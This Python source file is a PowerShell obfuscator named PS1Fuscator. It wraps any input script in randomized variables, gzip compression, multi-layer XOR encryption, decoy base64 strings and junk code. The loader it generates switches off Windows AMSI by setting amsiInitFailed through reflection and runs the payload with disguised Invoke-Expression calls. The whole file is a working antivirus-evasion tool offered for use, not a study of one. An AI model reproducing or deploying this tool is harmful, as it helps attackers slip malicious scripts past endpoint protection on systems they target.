import random
import string
import base64
import os
import gzip
import argparse
import hashlib

class PS1Fuscator:
    def __init__(self, layers=3, use_compression=True, use_reflection=True, key_complexity=5):
        self.var_map = {}
        self.layers = layers
        self.use_compression = use_compression
        self.use_reflection = use_reflection
        self.key_complexity = key_complexity
        self.fake_functions = []

    def generate_random_string(self, length=8):
        return ''.join(random.choice(string.ascii_letters) for _ in range(length))

    def generate_fake_base64_pool(self, count=10):
        pool = []
        for _ in range(count):
            fake_data = ''.join(random.choices(string.ascii_letters + string.digits, k=random.randint(50, 200)))
            pool.append(base64.b64encode(fake_data.encode()).decode())
        return pool

    def generate_dynamic_key_functions(self):
        functions = []
        func_names = []
        
        for i in range(self.key_complexity):
            func_name = self.generate_random_string(random.randint(8, 15))
            func_names.append(func_name)
            
            func_types = [
                f"""
function {func_name} {{
    param($x)
    $r = 0
    for($i=0; $i -lt $x.Length; $i++) {{
        $r += [int][char]$x[$i] * {random.randint(1, 99)}
    }}
    return ($r % {random.randint(100, 999)})
}}
""",
                f"""
function {func_name} {{
    param($d)
    $h = New-Object System.Security.Cryptography.MD5CryptoServiceProvider
    $b = [System.Text.Encoding]::UTF8.GetBytes($d + '{self.generate_random_string(10)}')
    $r = $h.ComputeHash($b)
    return [BitConverter]::ToString($r).Replace('-','').Substring(0,{random.randint(4, 16)})
}}
""",
                f"""
function {func_name} {{
    param($s)
    $o = ''
    for($i={random.randint(0, 5)}; $i -lt $s.Length; $i+={random.randint(2, 4)}) {{
        $o += $s[$i]
    }}
    return $o
}}
""",
                f"""
function {func_name} {{
    param($v)
    $k = {random.randint(1, 255)}
    $r = @()
    foreach($c in $v.ToCharArray()) {{
        $r += [char]([int]$c -bxor $k)
    }}
    return ($r -join '')
}}
"""
            ]
            
            functions.append(random.choice(func_types).strip())
        
        return functions, func_names

    def generate_key_calculation_code(self, func_names):
        var_seed = self.generate_random_string()
        var_parts = [self.generate_random_string() for _ in range(len(func_names))]
        var_final_key = self.generate_random_string()
        
        calculations = []
        calculations.append(f"${var_seed} = '{self.generate_random_string(20)}'")
        
        for i, (func_name, var_part) in enumerate(zip(func_names, var_parts)):
            if i == 0:
                calculations.append(f"${var_part} = {func_name} ${var_seed}")
            elif i < len(func_names) - 1:
                calculations.append(f"${var_part} = {func_name} ${var_parts[i-1]}")
            else:
                if "param" in func_name:
                    calculations.append(f"${var_part} = {func_name} ${var_parts[i-1]}")
                else:
                    calculations.append(f"${var_part} = {func_name}")
        
        key_combination = " + ".join([f"${vp}" for vp in var_parts])
        calculations.append(f"${var_final_key} = {key_combination}")
        
        return "\n".join(calculations), var_final_key

    def calculate_actual_key(self):
        seed = self.generate_random_string(20)
        key_material = seed
        for _ in range(self.key_complexity):
            h = hashlib.md5(key_material.encode()).hexdigest()
            key_material += h[:8]
        return key_material[:64]

    def randomize_variables(self, code):
        import re
        vars = list(set(re.findall(r'\$[a-zA-Z0-9_]+', code)))
        for var in vars:
            if var.lower() in ['$true', '$false', '$null', '$_', '$args', '$error', '$input', '$pid', '$home', '$psversiontable']:
                continue
            if var not in self.var_map:
                self.var_map[var] = '$' + self.generate_random_string(random.randint(5, 12))
            code = code.replace(var, self.var_map[var])
        return code

    def xor_cipher(self, data, key):
        return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

    def get_dead_code(self):
        junk = [
            f"${self.generate_random_string()} = {random.randint(1, 1000)}",
            f"if ($false) {{ write-host '{self.generate_random_string()}' }}",
            f"[void]@{random.randint(1,5)}",
            f"$null = Get-Date",
            f"Set-Alias -Name {self.generate_random_string(4)} -Value Write-Host -ErrorAction SilentlyContinue",
            f"${self.generate_random_string()} = [System.Environment]::TickCount",
            f"[GC]::Collect()",
        ]
        return random.choice(junk)

    def obfuscate_command(self, cmd):
        if cmd.lower() in ["iex", "invoke-expression"]:
            variants = [
                "&( $ShellId[1]+$ShellId[13]+'x')",
                "([char]73+[char]69+[char]88 -join '')",
                "I`E`X",
                "&('{1}{0}'-f'X','IE')",
                "&('I'+'E'+'X')",
            ]
            return random.choice(variants)
        return cmd

    def chunk_string(self, s, chunk_size=50):
        return [s[i:i+chunk_size] for i in range(0, len(s), chunk_size)]

    def obfuscate(self, script_content):
        print("[*] Starting advanced obfuscation...")
        
        print("[*] Randomizing variables...")
        code = self.randomize_variables(script_content)
        
        payload_bytes = code.encode('utf-16le')
        
        if self.use_compression:
            print("[*] Compressing payload...")
            payload_bytes = gzip.compress(payload_bytes)
        
        print(f"[*] Generating dynamic key with {self.key_complexity} complexity levels...")
        actual_key = self.calculate_actual_key()
        key_bytes = actual_key.encode('utf-8')
        
        print(f"[*] Applying {self.layers} layers of XOR encryption...")
        encrypted_bytes = payload_bytes
        layer_keys = []
        
        for layer in range(self.layers):
            layer_key = hashlib.sha256(f"{actual_key}{layer}".encode()).digest()[:32]
            encrypted_bytes = self.xor_cipher(encrypted_bytes, layer_key)
            layer_keys.append(base64.b64encode(layer_key).decode())
        
        b64_payload = base64.b64encode(encrypted_bytes).decode('utf-8')
        
        print("[*] Generating fake base64 pool...")
        fake_pool = self.generate_fake_base64_pool(15)
        
        payload_chunks = self.chunk_string(b64_payload, random.randint(80, 150))
        
        print("[*] Creating dynamic key calculation functions...")
        key_functions, func_names = self.generate_dynamic_key_functions()
        
        var_p = self.generate_random_string()
        var_d = self.generate_random_string()
        var_i = self.generate_random_string()
        var_s = self.generate_random_string()
        var_layer = self.generate_random_string()
        var_temp = self.generate_random_string()
        var_lk = self.generate_random_string()
        
        fake_pool_code = []
        for idx, fake_b64 in enumerate(fake_pool):
            fake_var = self.generate_random_string()
            fake_pool_code.append(f"${fake_var} = '{fake_b64}'")
        
        chunk_vars = []
        chunk_assembly = []
        for idx, chunk in enumerate(payload_chunks):
            chunk_var = self.generate_random_string()
            chunk_vars.append(f"${chunk_var}")
            chunk_assembly.append(f"${chunk_var} = '{chunk}'")
        
        payload_reconstruction = "\n".join(chunk_assembly)
        payload_join = " + ".join(chunk_vars)
        
        layer_keys_str = ",".join([f"'{lk}'" for lk in layer_keys])
        
        if self.use_compression:
            decompress_code = f"""
${var_temp} = New-Object System.IO.MemoryStream(,${var_d})
${var_s} = New-Object System.IO.MemoryStream
$gz = New-Object System.IO.Compression.GZipStream(${var_temp}, [System.IO.Compression.CompressionMode]::Decompress)
$gz.CopyTo(${var_s})
${var_s} = [System.Text.Encoding]::Unicode.GetString(${var_s}.ToArray())
"""
        else:
            decompress_code = f"${var_s} = [System.Text.Encoding]::Unicode.GetString(${var_d})"
        
        if self.use_reflection:
            exec_code = f"""
${var_temp} = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
if (${var_temp}) {{
    ${var_temp}.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
}}
{self.obfuscate_command('iex')} ${var_s}
"""
        else:
            exec_code = f"{self.obfuscate_command('iex')} ${var_s}"
        
        print("[*] Assembling final obfuscated script...")
        stub = f"""
{chr(10).join(key_functions)}
{self.get_dead_code()}
{chr(10).join(fake_pool_code[:5])}
{self.get_dead_code()}
{payload_reconstruction}
${var_p} = {payload_join}
{self.get_dead_code()}
{chr(10).join(fake_pool_code[5:10])}
{self.get_dead_code()}
${var_lk} = @({layer_keys_str})
${var_d} = [System.Convert]::FromBase64String(${var_p})
{self.get_dead_code()}
{chr(10).join(fake_pool_code[10:])}
for(${var_layer}={self.layers}-1; ${var_layer} -ge 0; ${var_layer}--) {{
    ${var_temp} = New-Object byte[] ${var_d}.Length
    $k = [System.Convert]::FromBase64String(${var_lk}[${var_layer}])
    for(${var_i}=0; ${var_i} -lt ${var_d}.Length; ${var_i}++) {{
        ${var_temp}[${var_i}] = ${var_d}[${var_i}] -bxor $k[${var_i} % $k.Length]
    }}
    ${var_d} = ${var_temp}
}}
{self.get_dead_code()}
{decompress_code}
{self.get_dead_code()}
{exec_code}
{self.get_dead_code()}
""".strip()
        
        print("[+] Obfuscation complete!")
        return stub

def main():
    parser = argparse.ArgumentParser(
        description='PS1Fuscator - Advanced PowerShell Obfuscator',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python ps1fuscator.py -i input/script.ps1
  python ps1fuscator.py -i input/script.ps1 -o output/custom.ps1
  python ps1fuscator.py -i input/script.ps1 -l 5 -k 10
  python ps1fuscator.py -i input/script.ps1 --no-compression --no-reflection
        '''
    )
    
    parser.add_argument('-i', '--input', required=True, help='Input PowerShell script')
    parser.add_argument('-o', '--output', help='Output file (default: output/input_fuscated.ps1)')
    parser.add_argument('-l', '--layers', type=int, default=3, help='Number of encryption layers (default: 3)')
    parser.add_argument('-k', '--key-complexity', type=int, default=5, help='Key calculation complexity (default: 5)')
    parser.add_argument('--no-compression', action='store_true', help='Disable GZIP compression')
    parser.add_argument('--no-reflection', action='store_true', help='Disable reflection-based AMSI bypass')
    
    args = parser.parse_args()
    
    if not os.path.exists(args.input):
        print(f"[!] Error: {args.input} not found.")
        return
    
    # Create output directory if it doesn't exist
    os.makedirs('output', exist_ok=True)
    
    with open(args.input, 'r', encoding='utf-8') as f:
        content = f.read()
    
    fuscator = PS1Fuscator(
        layers=args.layers,
        use_compression=not args.no_compression,
        use_reflection=not args.no_reflection,
        key_complexity=args.key_complexity
    )
    
    obfuscated = fuscator.obfuscate(content)
    
    # Default output to output folder
    if args.output:
        output_file = args.output
    else:
        input_basename = os.path.basename(args.input).replace(".ps1", "_fuscated.ps1")
        output_file = os.path.join("output", input_basename)
    
    with open(output_file, 'w', encoding='utf-8') as f:
        f.write(obfuscated)
    
    print(f"[+] Output saved to: {output_file}")
    print(f"[+] Layers: {args.layers}")
    print(f"[+] Key Complexity: {args.key_complexity}")
    print(f"[+] Compression: {not args.no_compression}")
    print(f"[+] AMSI Bypass: {not args.no_reflection}")


if __name__ == "__main__":
    main()
